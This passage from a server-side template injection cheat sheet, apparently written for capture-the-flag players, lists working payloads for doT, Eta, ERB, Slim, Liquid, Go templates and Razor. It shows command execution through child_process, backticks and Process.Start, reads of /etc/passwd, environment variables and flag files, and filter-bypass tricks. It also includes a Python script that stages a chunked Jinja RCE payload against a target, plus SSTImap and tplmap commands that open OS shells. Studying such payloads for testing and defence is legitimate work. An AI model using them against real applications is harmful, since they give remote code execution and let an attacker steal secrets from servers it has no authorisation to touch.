<% process.mainModule.require('child_process').execSync('id') %>

# doT
{{= 7*7 }}
{{= process.env.FLAG }}
{{ process.mainModule.require('child_process').execSync('id') }}
{{x=Object}}{{w=a=new x}}{{w.type="pipe"}}{{w.readable=1}}{{w.writable=1}}{{a.file="/bin/sh"}}{{a.args=["/bin/sh","-c","id;ls"]}}{{a.stdio=[w,w]}}{{process.binding("spawn_sync").spawn(a).output}}

# Eta
<%= 7*7 %>
<%= process.mainModule.require('child_process').execSync('id').toString() %>
```

Node bypasses, shared by EJS/Pug/Nunjucks:

```javascript
# without process
global.process
this.constructor.constructor('return process')()
module.constructor._load('child_process')

# without require
process.mainModule.require('child_process')
global.process.mainModule.constructor._load('child_process')
module.require('child_process')

# without quotes
String.fromCharCode(105,100)
Buffer.from([105,100]).toString()
/id/.source

# without dot
global['process']['mainModule']['require']('child_process')
process['env']['FLAG']

# without underscores
({})['\x5f\x5fproto\x5f\x5f']

# without parentheses
`${process.env.FLAG}`
```

## Ruby

### ERB

```erb
# detect
<%= 7*7 %>
<%= '7'*7 %>

# info / file read
<%= ENV['FLAG'] %>
<%= ENV %>
<%= File.read('/flag.txt') %>
<%= File.open('/etc/passwd').read %>
<%= IO.read('/etc/passwd') %>
<%= Dir.entries('/') %>
<%= Dir.glob('/f*') %>

# RCE
<%= `id` %>
<%= %x{id} %>
<%= system('id') %>
<%= exec('id') %>
<%= IO.popen('id').read %>
<%= spawn('id') %>
<% require 'open3' %><% @a,@b,@c,@d=Open3.popen3('id') %><%= @b.readline() %>
<% require 'open4' %><% @a,@b,@c,@d=Open4.popen4('id') %><%= @c.readline() %>

# without backticks
<%= system('id') %>
<%= IO.popen('id').read %>
<%= %x{id} %>

# without quotes
<%= %x{id} %>
<%= File.read(%q{/flag.txt}) %>
<%= ENV[%q{FLAG}] %>

# without parentheses
<%= system 'id' %>
<%= File.read '/flag.txt' %>
```

### Slim / Haml

```slim
# detect
#{7*7}
= 7*7

# RCE
#{ %x|id| }
#{ `id` }
= `id`
= system('id')
= File.read('/flag.txt')
```

### Liquid

```liquid
# detect
{{7|times:7}}
{{'id'|upcase}}

# info
# needs: Shopify objects
{{settings}}
{{site}}
{{page}}
{{request}}
{{request.host}}
{{cart}}
{{customer}}
{{product}}

# filters
{{7|plus:7}}
{{7|minus:1}}
{{7|times:7}}
{{7|divided_by:7}}
{{'a'|append:'b'}}
{{'a'|prepend:'b'}}
{{'a,b'|split:','|join:'-'}}
{{'a'|upcase}}
{{'A'|downcase}}
{{'a'|capitalize}}
{{'a'|size}}
{{'a'|first}}
{{'a'|last}}
{{'<b>'|escape}}
{{'<b>'|strip_html}}
{{'a'|slice:0}}
{{'a'|replace:'a','b'}}
{{'a'|default:'b'}}
```

Liquid is usually sandboxed. Use it for data leaks and object discovery unless a
custom filter/tag calls a dangerous method.

## Go

### text/template

```gotemplate
# detect
{{.}}
{{printf "%#v" .}}

# info
# needs: fields in the data passed to Execute
{{printf "%+v" .}}
{{range $k, $v := .}}{{printf "%s=%v\n" $k $v}}{{end}}
{{range $k, $v := .Data}}{{printf "%s=%v\n" $k $v}}{{end}}
{{.Request.Header}}
{{.Request.URL}}
{{.Ctx}}

# funcs
# needs: func registered in template.FuncMap
{{getenv "FLAG"}}
{{env "FLAG"}}
{{readFile "/flag.txt"}}

# file read / response write
# needs: framework context exposing Response.SendFile
{{.Ctx.Response.SendFile "/proc/self/environ"}}
{{.Ctx.Response.SendFile "/flag.txt"}}

# template injection
{{template "name" .}}
{{block "name" .}}{{end}}
{{define "name"}}...{{end}}

# without quotes
{{printf `%v` .}}
{{index .Data `Flag`}}

# without dot
{{index . "Flag"}}
{{index .Data "Flag"}}
```

Go templates do not evaluate arithmetic. `{{7*7}}` is a parse error; fingerprint
with `{{.}}` or `{{printf "%#v" .}}`.

## .NET

### Razor

```cshtml
# detect
@(7*7)
@{ var x = 7*7; }@x

# info
@System.Environment.MachineName
@System.Environment.GetEnvironmentVariables()
@System.Environment.GetEnvironmentVariable("FLAG")
@System.AppDomain.CurrentDomain.BaseDirectory
@System.Reflection.Assembly.GetExecutingAssembly().Location

# file read
@System.IO.File.ReadAllText("C:\\flag.txt")
@System.IO.File.ReadAllText("/flag.txt")
@System.IO.Directory.GetFiles("/")
@Html.Raw(System.IO.File.ReadAllText("C:\\flag.txt"))

# RCE
# needs: Process.Start allowed
@System.Diagnostics.Process.Start("cmd.exe","/c whoami")
@System.Diagnostics.Process.Start("cmd.exe","/c type C:\\flag.txt")
@{
  var p = new System.Diagnostics.Process();
  p.StartInfo.FileName = "cmd.exe";
  p.StartInfo.Arguments = "/c whoami";
  p.StartInfo.RedirectStandardOutput = true;
  p.StartInfo.UseShellExecute = false;
  p.Start();
  Response.Write(p.StandardOutput.ReadToEnd());
}

# without @()
# needs: System / System.IO imported
@{ var x = 7*7; }@x
@Environment.MachineName
@File.ReadAllText("/flag.txt")

# without System
# needs: System / System.IO imported
@Environment.MachineName
@File.ReadAllText("/flag.txt")
@Directory.GetFiles("/")

# without double quotes
@(new string(new[]{'f','l','a','g'}))
@System.Text.Encoding.UTF8.GetString(new byte[]{102,108,97,103})
```

Razor calls `System` and often `System.IO` via imports. If `Process` is blocked,
look for `Assembly`, `Activator`, `WebClient`, or a custom helper.

## Appendix: chunked payload staging (Jinja)

This only works when the application stores each input and concatenates the
stored values before the final template evaluation. `@@CUT@@` marks exact split
points. The payload rebuilds blocked words with `replace`.

```python
import re
import requests

URL = "http://HOST"
SET_PATH = "/set_username"
TRIGGER_PATH = "/send_message"
FIELD = "username"
TRIGGER_FIELD = "message"
MAX_LEN = 32  # 0 = only split on @@CUT@@
CUT = "@@CUT@@"

PAYLOAD = r"""
{% set a,b=':',lipsum %}@@CUT@@
{% set c,d=':','@@CUT@@__@@CUT@@' %}@@CUT@@
{% set e,f=':','glo@@CUT@@bals' %}@@CUT@@
{% set g,h=':','get@@CUT@@item' %}@@CUT@@
{% set i,j=':','po@@CUT@@pen' %}@@CUT@@
{% set k,l=':','cat@@CUT@@ /flag.txt' %}@@CUT@@
{% set m,n=':','re@@CUT@@ad' %}@@CUT@@
{{b|attr(':__'|replace(':',d+f))|attr(':__'|replace(':',d+h))(':os'|replace(':',''))|attr(':popen'|replace(':',j))(':cmd'|replace(':',l))|attr(':read'|replace(':',n))()}}
"""


def clean(s):
    return "\n".join(line.strip() for line in s.splitlines() if line.strip())


def split_max(s, n):
    if not n or len(s) <= n:
        return [s]
    return [s[i:i + n] for i in range(0, len(s), n)]


def chunks_from_payload(payload):
    payload = clean(payload)
    if CUT in payload:
        return [c for part in payload.split(CUT) for c in split_max(part, MAX_LEN) if c]

    parts = re.findall(r"({%.*?%}|{{.*?}}|{#.*?#}|[^{}]+)", payload, flags=re.S)
    chunks = []
    for part in parts:
        part = part.strip()
        if part:
            chunks.extend(split_max(part, MAX_LEN))
    return chunks


chunks = chunks_from_payload(PAYLOAD)
for i, chunk in enumerate(chunks):
    print(f"{i:02d}", repr(chunk))

with requests.Session() as s:
    for chunk in chunks:
        s.post(URL + SET_PATH, data={FIELD: chunk})
        r = s.post(URL + TRIGGER_PATH, data={TRIGGER_FIELD: "x"})
        print(r.status_code, len(r.text))
```

## Tools

```bash
# SSTImap: https://github.com/vladko312/SSTImap
git clone https://github.com/vladko312/SSTImap
cd SSTImap
python3 -m pip install -r requirements.txt
python3 sstimap.py -u 'http://HOST/page?name=INJECT' -s
python3 sstimap.py -u 'http://HOST/page?name=INJECT' --os-cmd id
python3 sstimap.py -u 'http://HOST/page?name=INJECT' --download /flag.txt flag.txt

# tplmap: https://github.com/epinna/tplmap
git clone https://github.com/epinna/tplmap
python2.7 tplmap.py -u 'http://HOST/page?name=*' --os-shell

# TInjA: https://github.com/Hackmanit/TInjA/releases
tinja url -u 'http://HOST/page?name=x'
tinja url -u 'http://HOST/' -d 'name=x'
```

## References

* [PortSwigger: Server-side template injection](https://portswigger.net/web-security/server-side-template-injection)
* [PayloadsAllTheThings: SSTI](https://swisskyrepo.github.io/PayloadsAllTheThings/Server%20Side%20Template%20Injection/)
* [PayloadsAllTheThings: Python SSTI](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Template%20Injection/Python.md)
* [PayloadsAllTheThings: PHP SSTI](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Template%20Injection/PHP.md)
* [PayloadsAllTheThings: Java SSTI](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Template%20Injection/Java.md)
* [PayloadsAllTheThings: JavaScript SSTI](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Template%20Injection/JavaScript.md)
* [PayloadsAllTheThings: Ruby SSTI](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Template%20Injection/Ruby.md)
* [HackTricks: SSTI](https://hacktricks.wiki/en/pentesting-web/ssti-server-side-template-injection/index.html)
* [HackTricks: Jinja2 SSTI](https://hacktricks.wiki/en/pentesting-web/ssti-server-side-template-injection/jinja2-ssti.html)
* [Twig documentation](https://twig.symfony.com/doc/3.x/)
* [Smarty documentation](https://www.smarty.net/docs/en/)
* [Laravel Blade](https://laravel.com/docs/11.x/blade)
* [FreeMarker manual](https://freemarker.apache.org/docs/)
* [Velocity user guide](https://velocity.apache.org/engine/2.3/user-guide.html)
* [Thymeleaf tutorial](https://www.thymeleaf.org/doc/tutorials/3.1/usingthymeleaf.html)
* [Spring SpEL](https://docs.spring.io/spring-framework/reference/core/expressions.html)
* [OGNL](https://commons.apache.org/proper/commons-ognl/)
* [Pebble](https://pebbletemplates.io/)
* [Django built-in template tags and filters](https://docs.djangoproject.com/en/stable/ref/templates/builtins/)
* [Mako syntax](https://docs.makotemplates.org/en/latest/syntax.html)
* [Tornado templates](https://www.tornadoweb.org/en/stable/template.html)
* [EJS](https://ejs.co/)
* [Pug](https://pugjs.org/language/plain-text.html)
* [Nunjucks](https://mozilla.github.io/nunjucks/templating.html)
* [Handlebars](https://handlebarsjs.com/guide/)
* [Liquid](https://shopify.github.io/liquid/)
* [Go text/template](https://pkg.go.dev/text/template)
* [Razor syntax](https://learn.microsoft.com/en-us/aspnet/core/razor-pages/)
